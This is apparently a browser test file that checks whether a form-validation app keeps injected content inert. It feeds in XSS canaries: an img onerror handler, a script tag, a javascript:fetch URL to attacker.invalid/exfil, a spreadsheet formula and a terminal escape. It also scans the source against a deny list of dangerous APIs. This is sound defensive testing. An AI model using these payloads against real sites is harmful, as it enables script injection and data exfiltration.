import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import test, { after, before } from "node:test";

import {
  assertNoStorage,
  browserNames,
  fillValid,
  openBrowser,
  requestLog,
  startHarness,
  validCase,
} from "./helpers.mjs";

let harness;
before(async () => { harness = await startHarness(); });
after(async () => { await harness.close(); });

const canaries = [
  "<img src=x onerror=globalThis.__apoExecuted=1>",
  "<script>globalThis.__apoExecuted=1</script>",
  "javascript:fetch('https://attacker.invalid/exfil')",
  "=HYPERLINK(\"https://attacker.invalid\")",
  "\u001b]2;CANARY\u0007",
  "CANARY_SIGNATURE_0xaaaaaaaa",
  "CANARY_QUERY_secret_token",
];

for (const browserName of browserNames) {
  test(`${browserName}: active content and sensitive canaries remain inert and undisclosed`, async (t) => {
    const vector = structuredClone(validCase);
    vector.inputs[1].input.resource.description = canaries.join(" | ");
    vector.inputs[1].input.resource.unknownCanary = canaries[0];
    vector.inputs[2].input.payload.signature = canaries[5];
    const page = await openBrowser(t, browserName);
    await page.evaluate(() => {
      globalThis.__apoExecuted = 0;
      globalThis.__apoLastObjectUrlRevoked = false;
    });
    const requests = requestLog(page);
    await fillValid(page, vector);
    const before = requests.length;
    await page.locator("#validate").click();
    await page.locator("#results:not([hidden])").waitFor();
    const bodyText = await page.locator("body").textContent();
    const preview = await page.locator("#export-preview").inputValue();
    for (const canary of canaries) {
      assert.equal(bodyText.includes(canary), false, `DOM leaked ${canary}`);
      assert.equal(preview.includes(canary), false, `export leaked ${canary}`);
    }
    assert.equal(await page.evaluate(() => globalThis.__apoExecuted), 0);
    assert.equal(await page.locator("img, iframe, object, embed").count(), 0);
    assert.equal(requests.length, before, "validation caused network requests");
    await page.locator("#confirm-export").check();
    const downloadEvent = page.waitForEvent("download");
    await page.locator("#download-export").click();
    const download = await downloadEvent;
    const bytes = await readFile(await download.path(), "utf8");
    for (const canary of canaries) assert.equal(bytes.includes(canary), false);
    assert.equal(requests.length, before, "download caused network requests");
    await assertNoStorage(page);
  });
}

test("production source has no active DOM, dynamic code, storage or network escape", async () => {
  const files = ["main", "input", "render", "export"];
  const forbidden = [
    "innerHTML", "outerHTML", "insertAdjacentHTML", "eval(", "new Function",
    "createElement(\"script\")", "createElement('script')", "fetch(", "XMLHttpRequest",
    "WebSocket", "sendBeacon", "localStorage", "sessionStorage", "indexedDB",
    "caches.", "serviceWorker", "document.cookie",
  ];
  for (const file of files) {
    const source = await readFile(new URL(`../src/${file}.ts`, import.meta.url), "utf8");
    for (const token of forbidden) assert.equal(source.includes(token), false, `${file}.ts contains ${token}`);
  }
});
